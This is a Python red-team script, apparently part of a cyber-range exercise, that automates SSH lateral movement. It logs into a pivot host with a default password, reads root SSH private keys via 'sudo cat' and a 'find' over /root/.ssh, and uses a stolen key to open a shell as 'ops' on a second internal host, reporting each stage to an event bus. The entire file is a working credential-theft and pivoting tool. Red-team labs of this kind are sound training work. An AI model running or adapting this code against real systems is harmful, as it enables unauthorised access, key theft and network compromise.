"""Path L1 — SSH 키 신뢰 측면이동 (T1021.004 + T1552.004).

ubuntu-arena root의 SSH 개인키를 이용해 arena-internal로 이동한다.
선행 조건: P1/P2/P3으로 ubuntu-arena root 획득.
"""

from __future__ import annotations

import os
import tempfile

import paramiko

from lib.event_bus import publish

PIVOT_HOST = os.environ.get("TARGET_HOST", "10.66.10.20")
LATERAL_HOST = os.environ.get("LATERAL_HOST", "10.66.20.30")
PIVOT_USER = "root"
PIVOT_PASS = os.environ.get("FOOTHOLD_PASS", "password123")
KEY_PATHS = ["/root/.ssh/id_ed25519", "/root/.ssh/id_rsa", "/root/.ssh/arena_internal_key"]


def get_pivot_shell() -> paramiko.SSHClient | None:
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    try:
        client.connect(PIVOT_HOST, port=22, username="deploy", password=PIVOT_PASS, timeout=5)
        return client
    except Exception as e:
        print(f"[red] pivot SSH 실패: {e}")
        return None


def find_ssh_key(client: paramiko.SSHClient) -> str | None:
    for path in KEY_PATHS:
        _, stdout, _ = client.exec_command(f"sudo cat {path} 2>/dev/null", timeout=5)
        content = stdout.read().decode()
        if "PRIVATE KEY" in content:
            print(f"[red] SSH key found: {path}")
            return content
    _, stdout, _ = client.exec_command("sudo find /root/.ssh -name 'id_*' -o -name '*key' 2>/dev/null", timeout=5)
    for line in stdout.read().decode().splitlines():
        _, so2, _ = client.exec_command(f"sudo cat {line.strip()} 2>/dev/null", timeout=5)
        content = so2.read().decode()
        if "PRIVATE KEY" in content:
            print(f"[red] SSH key found: {line.strip()}")
            return content
    return None


def lateral_move(key_content: str) -> bool:
    with tempfile.NamedTemporaryFile(mode="w", suffix=".pem", delete=False) as f:
        f.write(key_content)
        key_file = f.name
    os.chmod(key_file, 0o600)

    try:
        key = paramiko.Ed25519Key.from_private_key_file(key_file)
    except Exception:
        try:
            key = paramiko.RSAKey.from_private_key_file(key_file)
        except Exception as e:
            print(f"[red] key parse failed: {e}")
            return False
    finally:
        os.unlink(key_file)

    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    try:
        client.connect(LATERAL_HOST, port=22, username="ops", pkey=key, timeout=10)
        _, stdout, _ = client.exec_command("hostname && id", timeout=5)
        output = stdout.read().decode().strip()
        print(f"[red] lateral shell: {output}")
        client.close()
        return True
    except Exception as e:
        print(f"[red] lateral SSH failed: {e}")
        return False


if __name__ == "__main__":
    publish("red.attempt.started", {"attempt": "L1", "path": "lateral"})
    print("[red] Path L1 — SSH 키 신뢰 측면이동")

    pivot = get_pivot_shell()
    if not pivot:
        publish("red.done", {"summary": "pivot 접속 실패"})
        raise SystemExit(0)

    key = find_ssh_key(pivot)
    pivot.close()
    if not key:
        print("[red] SSH 키 미발견")
        publish("red.stage.result", {"stage": "key_find", "ok": False})
        publish("red.done", {"summary": "SSH 키 미발견"})
        raise SystemExit(0)

    if lateral_move(key):
        publish("red.foothold", {"host": "arena-internal", "user": "ops", "uid": 1000, "path": "L1"})
    else:
        publish("red.stage.result", {"stage": "lateral_ssh", "ok": False})

    publish("red.done", {"summary": "SSH 키 측면이동 완료"})
